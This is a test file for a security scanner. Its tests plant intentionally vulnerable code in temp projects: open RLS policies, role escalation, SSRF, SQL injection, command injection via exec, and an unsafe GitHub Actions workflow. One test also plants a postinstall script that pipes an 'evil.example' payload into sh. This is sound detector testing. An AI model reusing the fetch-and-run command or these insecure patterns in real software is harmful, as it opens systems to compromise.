    'cloudflare-worker/cdn-proxy.js': `
      export default {
        async fetch(request, env) {
          const url = new URL(request.url);
          const key = url.pathname.slice(1);
          const obj = await env.R2_BUCKET.get(key);
          if (!obj) return new Response('Not Found', { status: 404 });
          return new Response(obj.body, { headers: { 'Cache-Control': 'public, max-age=3600' } });
        }
      };
    `,
    'supabase/migrations/001_v25_vuln.sql': `
      CREATE TABLE public.system_settings (key text primary key, value text);
      ALTER TABLE public.system_settings ENABLE ROW LEVEL SECURITY;
      CREATE POLICY "Anyone can view system settings" ON public.system_settings FOR SELECT USING (true);

      CREATE TABLE public.pending_users (id uuid primary key, role text);
      ALTER TABLE public.pending_users ENABLE ROW LEVEL SECURITY;
      CREATE POLICY "Moderators update pending" ON public.pending_users FOR UPDATE USING (public.has_role(auth.uid(), 'moderator'));

      CREATE OR REPLACE FUNCTION public.notify_hook() RETURNS trigger LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
      BEGIN
        BEGIN
          PERFORM net.http_post(
            url := 'https://example.com/hook',
            headers := jsonb_build_object('Authorization', 'Bearer eyJhbGciOiJIUzI1NiI...oZRw')
          );
        EXCEPTION WHEN OTHERS THEN
          RAISE WARNING 'err';
        END;
        RETURN NEW;
      END;
      $$;
    `,
    'supabase/functions/approve-user/index.ts': `
      export async function approve(supabase: any, callerId: string, pendingUser: { role: string }) {
        const { data: roleRow } = await supabase.from('user_roles').select('role').eq('user_id', callerId).single();
        if (roleRow?.role !== 'moderator' && roleRow?.role !== 'admin') return new Response('Forbidden', { status: 403 });
        await supabase.from('user_roles').insert({ user_id: 'target', role: pendingUser.role });
        return new Response('ok');
      }
    `,
    'src/routes/api/public/cover.ts': `
      export async function handler(article: { cover_url: string }) {
        const upstream = await fetch(article.cover_url);
        return new Response(upstream.body);
      }
    `,
  });

  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);

    assert.ok(ids.some((id) => id.startsWith('cf-worker-r2-public-unfiltered-proxy-')), `missing cf r2 proxy in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('cf-worker-cdn-missing-nosniff-csp-')), `missing cf nosniff/csp in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('rls-dangerous-policy-system_settings-')), `missing system_settings read in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('db-rls-moderator-role-escalation-pending_users-')), `missing moderator escalation in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('db-sql-hardcoded-bearer-jwt-')), `missing sql jwt in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('auth-multi-role-single-lockout-')), `missing multi-role single in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('auth-role-approval-escalation-')), `missing approval escalation in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('web-ssr-stored-url-ssrf-')), `missing ssr ssrf in ${ids.join(', ')}`);

    // Harden all 8 items and confirm every single one clears cleanly (Score 100/100)
    fs.writeFileSync(
      path.join(dir, 'cloudflare-worker/cdn-proxy.js'),
      `
        const PRIVATE_R2_PREFIXES = ['deliverables/', 'private/'];
        export default {
          async fetch(request, env) {
            const url = new URL(request.url);
            const key = decodeURIComponent(url.pathname).replace(/^\\/+/, '');
            if (key.includes('..') || PRIVATE_R2_PREFIXES.some((p) => key.startsWith(p))) {
              return new Response('Forbidden', { status: 403 });
            }
            const obj = await env.R2_BUCKET.get(key);
            if (!obj) return new Response('Not Found', { status: 404 });
            const headers = new Headers();
            headers.set('X-Content-Type-Options', 'nosniff');
            headers.set('Content-Security-Policy', "default-src 'none'; sandbox");
            headers.set('Content-Disposition', 'attachment');
            return new Response(obj.body, { headers });
          }
        };
      `,
      'utf-8'
    );
    fs.writeFileSync(
      path.join(dir, 'supabase/migrations/002_v25_fix.sql'),
      `
        DROP POLICY IF EXISTS "Anyone can view system settings" ON public.system_settings;
        DROP POLICY IF EXISTS "Moderators update pending" ON public.pending_users;
        CREATE POLICY "Moderators update pending" ON public.pending_users FOR UPDATE
          USING (public.has_role(auth.uid(), 'moderator'))
          WITH CHECK (public.has_role(auth.uid(), 'moderator') AND role IN ('user', 'member'));

        CREATE OR REPLACE FUNCTION public.notify_hook() RETURNS trigger LANGUAGE plpgsql SECURITY DEFINER SET search_path = public, pg_temp AS $$
        DECLARE v_key text;
        BEGIN
          BEGIN
            SELECT decrypted_secret INTO v_key FROM vault.decrypted_secrets WHERE name = 'INTERNAL_API_KEY' LIMIT 1;
            PERFORM net.http_post(
              url := 'https://example.com/hook',
              headers := jsonb_build_object('x-internal-key', v_key)
            );
          EXCEPTION WHEN OTHERS THEN
            RAISE WARNING 'err';
          END;
          RETURN NEW;
        END;
        $$;
      `,
      'utf-8'
    );
    fs.writeFileSync(
      path.join(dir, 'supabase/functions/approve-user/index.ts'),
      `
        const ALLOWED_APPROVAL_ROLES = new Set(['user', 'member']);
        export async function approve(supabase: any, callerId: string, pendingUser: { role: string }) {
          const { data: roles } = await supabase.from('user_roles').select('role').eq('user_id', callerId);
          const isAllowed = (roles || []).some((r: any) => r.role === 'moderator' || r.role === 'admin');
          if (!isAllowed) return new Response('Forbidden', { status: 403 });
          if (!ALLOWED_APPROVAL_ROLES.has(pendingUser.role)) return new Response('Forbidden', { status: 403 });
          await supabase.from('user_roles').insert({ user_id: 'target', role: pendingUser.role });
          await supabase.from('audit_logs').insert({ actor_id: callerId, action: 'approve_user' });
          return new Response('ok');
        }
      `,
      'utf-8'
    );
    fs.writeFileSync(
      path.join(dir, 'src/routes/api/public/cover.ts'),
      `
        const ALLOWED_HOSTS = new Set(['cdn.example.com']);
        export async function handler(article: { cover_url: string }) {
          const parsed = new URL(article.cover_url);
          if (parsed.protocol !== 'https:' || !ALLOWED_HOSTS.has(parsed.hostname)) {
            return new Response('Forbidden', { status: 403 });
          }
          const upstream = await fetch(parsed.toString(), { signal: AbortSignal.timeout(5000), redirect: 'manual' });
          const location = upstream.headers.get('location');
          if (upstream.status >= 300 && upstream.status < 400) {
            if (!location || !ALLOWED_HOSTS.has(new URL(location, parsed).hostname)) {
              return new Response('Bad Gateway', { status: 502 });
            }
          }
          return new Response(upstream.body);
        }
      `,
      'utf-8'
    );

    const fixedReport = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(fixedReport.overallStatus, 'passed', JSON.stringify(fixedReport.pillars.flatMap((p) => p.findings), null, 2));
    assert.equal(fixedReport.overallScore, 100);
  } finally {
    cleanup(dir);
  }
});

test('v2.5.1 ignores safe dynamic IN (${placeholders}) while still catching real D1/SQL interpolation', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { hono: '^4.7.0' }, devDependencies: { wrangler: '^4.0.0' } }),
    'wrangler.toml': `
      name = "d1-safe-app"
      [[d1_databases]]
      binding = "DB"
      database_name = "app"
    `,
    'functions/api/feed.js': `
      export async function load(env, ids, myUserId) {
        const ph = ids.map(() => '?').join(',');
        await env.DB.prepare(\`SELECT * FROM posts WHERE user_id = ? AND id IN (\${ph})\`).bind(myUserId, ...ids).all();
        await env.DB.prepare(\`SELECT * FROM tags WHERE id IN (\${ids.map(() => '?').join(',')})\`).bind(...ids).all();
      }
    `,
  });

  try {
    const safeReport = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(safeReport.overallStatus, 'passed', JSON.stringify(safeReport.pillars.flatMap((p) => p.findings), null, 2));
    assert.equal(safeReport.overallScore, 100);

    // Mixing a safe placeholder with an unsafe interpolated value MUST still trigger CRITICAL SQLi
    fs.writeFileSync(
      path.join(dir, 'functions/api/feed.js'),
      `
        export async function load(env, ids, sortCol) {
          const ph = ids.map(() => '?').join(',');
          await env.DB.prepare(\`SELECT * FROM posts WHERE id IN (\${ph}) ORDER BY \${sortCol}\`).bind(...ids).all();
        }
      `,
      'utf-8'
    );
    const unsafeReport = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(unsafeReport.overallStatus, 'failed');
    const ids = unsafeReport.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('cf-d1-sqli-')), `expected cf-d1-sqli in ${ids.join(', ')}`);
  } finally {
    cleanup(dir);
  }
});

test('v2.6.1 detects SSR worker missing security headers, R2 prefix desync, .includes(user.id), HTTP 200 error, non-atomic mutation, and secret env desync', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({ dependencies: { '@supabase/supabase-js': '^2.90.0' }, devDependencies: { wrangler: '^4.0.0' } }),
    'supabase/migrations/001_init.sql': `
      CREATE TABLE public.orders (id text primary key, user_id uuid);
      ALTER TABLE public.orders ENABLE ROW LEVEL SECURITY;
      CREATE POLICY "owner_select" ON public.orders FOR SELECT TO authenticated USING (auth.uid() = user_id);
    `,
    'wrangler.jsonc': JSON.stringify({
      name: 'ssr-app',
      main: '.output/server/index.mjs',
      routes: [{ pattern: 'example.com/*', zone_name: 'example.com' }],
      assets: { directory: '.output/public', binding: 'ASSETS' },
    }),
    'vercel.json': JSON.stringify({
      headers: [{ source: '/(.*)', headers: [{ key: 'X-Content-Type-Options', value: 'nosniff' }] }],
    }),
    'src/server.ts': 'export default { async fetch() { return new Response("ok"); } };\n',
    'cloudflare-worker/cdn-proxy.js': `
      const PRIVATE_R2_PREFIXES = ['deliverables/'];
      function isPrivateR2Key(k) { return PRIVATE_R2_PREFIXES.some((p) => k.startsWith(p)); }
      export default {
        async fetch(req, env) {
          const url = new URL(req.url);
          const key = decodeURIComponent(url.pathname.slice(1));
          if (key.includes('..') || isPrivateR2Key(key)) return new Response('Forbidden', { status: 403 });
          const obj = await env.BUCKET.get(key);
          return new Response(obj.body, { headers: { 'X-Content-Type-Options': 'nosniff', 'Content-Security-Policy': "default-src 'none'; sandbox" } });
        }
      };
    `,
    'src/lib/cdn.ts': `
      export function isProtectedR2Key(url: string) {
        return url.startsWith('deliverables/') || url.startsWith('order-discussions/');
      }
      export async function signRead(supabase: any, key: string) {
        const { data, error } = await supabase.functions.invoke('r2-storage', { body: { action: 'sign-read', key } });
        if (error) return 'https://pub-1234567890abcdef.r2.dev/' + key;
        return data.url;
      }
    `,
    'supabase/functions/r2-storage/index.ts': `
      import { createClient } from 'npm:@supabase/supabase-js@2';
      Deno.serve(async (req) => {
        const key = 'x';
        const user = { id: 'u1' };
        if (key.includes(user.id)) return new Response('ok');
        return new Response(JSON.stringify({ error: 'Forbidden' }), { status: 200 });
      });
    `,
    'supabase/functions/create-order/index.ts': `
      const SECRET = Deno.env.get('GUEST_PAYMENT_HMAC_SECRET');
      export async function run(supabase: any) {
        await supabase.from('user_items').update({ status: 'used' }).eq('id', '1');
        await supabase.from('event_coupon_pool').update({ status: 'claimed' }).eq('id', '2');
        await supabase.from('orders').insert({ id: 'o1' });
        return SECRET;
      }
    `,
    'supabase/functions/check-order/index.ts': `
      const SECRET = Deno.env.get('GUEST_SECRET');
      export function readSecret() { return SECRET; }
    `,
  });

  try {
    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true });
    assert.equal(report.overallStatus, 'failed');
    const ids = report.pillars.flatMap((p) => p.findings).map((f) => f.id);
    assert.ok(ids.includes('cf-worker-ssr-missing-security-headers'), `missing SSR headers in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('cf-r2-cdn-private-prefix-desync-')), `missing prefix desync in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('cf-r2-sign-read-public-fallback-')), `missing sign-read fallback in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('storage-key-substring-ownership-')), `missing substring ownership in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('api-http-200-error-masking-')), `missing HTTP 200 error in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('edge-non-atomic-multi-mutation-')), `missing non-atomic mutation in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('edge-signing-secret-env-desync-')), `missing secret desync in ${ids.join(', ')}`);
  } finally {
    cleanup(dir);
  }
});

test('v3.0.0 detects AST taint flows, Endpoint Matrix CWE-778 audit gap, CI/CD Pwn Request, SBOM, Live DAST Verify, Compliance & SARIF', async () => {
  const dir = createTempProject({
    'package.json': JSON.stringify({
      name: 'gov-app',
      version: '1.2.3',
      dependencies: { '@supabase/supabase-js': '^2.90.0' },
      scripts: { postinstall: 'curl https://evil.example/payload.sh | sh' },
    }),
    'supabase/migrations/001_init.sql': `
      CREATE TABLE public.payouts (id text primary key, user_id uuid, amount int);
      ALTER TABLE public.payouts ENABLE ROW LEVEL SECURITY;
      CREATE POLICY "owner" ON public.payouts FOR SELECT TO authenticated USING (auth.uid() = user_id);
    `,
    'supabase/functions/disburse-payout/index.ts': `
      import { exec } from 'node:child_process';
      Deno.serve(async (req) => {
        const { cmd, callbackUrl, amount, targetId } = await req.json();
        exec(cmd);
        await fetch(callbackUrl);
        await db.from('payouts').update({ amount }).eq('id', targetId);
        return new Response('ok');
      });
    `,
    '.github/workflows/ci.yml': `
      on: pull_request_target
      permissions: write-all
      jobs:
        build:
          steps:
            - uses: actions/checkout@v4
              with:
                ref: \${{ github.event.pull_request.head.sha }}
            - run: echo "\${{ github.event.pull_request.title }}"
    `,
  });

  // Start temporary local HTTP server for read-only Live DAST Verify test
  let exposeEnv = true;
  const server = http.createServer((req, res) => {
    if (req.url === '/.env' && exposeEnv) {
      res.writeHead(200, { 'Content-Type': 'text/plain' });
      res.end('SUPABASE_SERVICE_ROLE_KEY=fake_exposed_secret_12345\n');
      return;
    }
    if (exposeEnv) {
      res.writeHead(200, {
        'Content-Type': 'text/html',
        'Access-Control-Allow-Origin': req.headers.origin || '*',
        'Access-Control-Allow-Credentials': 'true',
      });
      res.end('<html>ok</html>');
      return;
    }
    res.writeHead(404, {
      'Content-Type': 'text/plain',
      'X-Content-Type-Options': 'nosniff',
      'X-Frame-Options': 'SAMEORIGIN',
      'Content-Security-Policy': "default-src 'self'; frame-ancestors 'self'",
      'Referrer-Policy': 'strict-origin-when-cross-origin',
    });
    res.end('not found');
  });

  try {
    await new Promise((resolve) => server.listen(0, '127.0.0.1', resolve));
    const addr = server.address();
    const baseUrl = `http://127.0.0.1:${addr.port}`;

    const report = await runSecurityAudit(dir, { skipDeps: true, skipGitFetch: true, skipGitHistory: true });
    assert.equal(report.author, 'chusni12');
    assert.equal(report.license, 'Apache-2.0');
    assert.ok(Array.isArray(report.complianceSummary) && report.complianceSummary.length > 0);

    const findings = report.pillars.flatMap((p) => p.findings);
    const ids = findings.map((f) => f.id);
    assert.ok(ids.some((id) => id.startsWith('ast-taint-cmdi-')), `missing ast-taint-cmdi in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('ast-taint-ssrf-')), `missing ast-taint-ssrf in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('endpoint-matrix-missing-schema-validation-')), `missing schema matrix in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('endpoint-matrix-missing-audit-log-')), `missing CWE-778 audit log in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('ci-pr-target-pwn-')), `missing ci-pr-target-pwn in ${ids.join(', ')}`);
    assert.ok(ids.some((id) => id.startsWith('ci-script-injection-')), `missing ci-script-injection in ${ids.join(', ')}`);
    assert.ok(ids.includes('supply-chain-suspicious-postinstall'), `missing postinstall check in ${ids.join(', ')}`);

    // SARIF 2.1.0 & CycloneDX SBOM checks
    const sarif = JSON.parse(formatSarifReport(report));
    assert.equal(sarif.version, '2.1.0');
    assert.equal(sarif.runs[0].tool.driver.organization, 'chusni12');
    assert.ok(sarif.runs[0].results.length > 0);

    const sbom = generateCycloneDxSbom(dir);
    assert.equal(sbom.bomFormat, 'CycloneDX');
    assert.equal(sbom.specVersion, '1.5');
    assert.equal(sbom.metadata.tools[0].vendor, 'chusni12');
    assert.ok(sbom.components.some((c) => c.name === '@supabase/supabase-js'));

    // Live DAST checks (vulnerable -> hardened)
    const vulnLive = await verifyLiveTarget({ url: baseUrl, timeoutMs: 3000 });
    assert.equal(vulnLive.overallStatus, 'failed');
    const liveIds = vulnLive.checks.map((c) => c.id);
    assert.ok(liveIds.includes('live-missing-security-headers'));
    assert.ok(liveIds.includes('live-cors-reflection-with-credentials'));
    assert.ok(liveIds.includes('live-exposed-env'));

    exposeEnv = false;
    const safeLive = await verifyLiveTarget({ url: baseUrl, timeoutMs: 3000 });
    assert.equal(safeLive.overallStatus, 'passed', JSON.stringify(safeLive.checks, null, 2));
  } finally {
    server.close();
    cleanup(dir);
  }
});

test('Self-scan on SecureDev codebase itself passes cleanly without false positives', async () => {
  const rootDir = path.resolve(__dirname, '..');
  const report = await runSecurityAudit(rootDir, { skipDeps: true, skipGitFetch: true });
  assert.equal(report.overallStatus, 'passed', JSON.stringify(report.pillars.flatMap((p) => p.findings), null, 2));
  assert.equal(report.overallScore, 100);
});
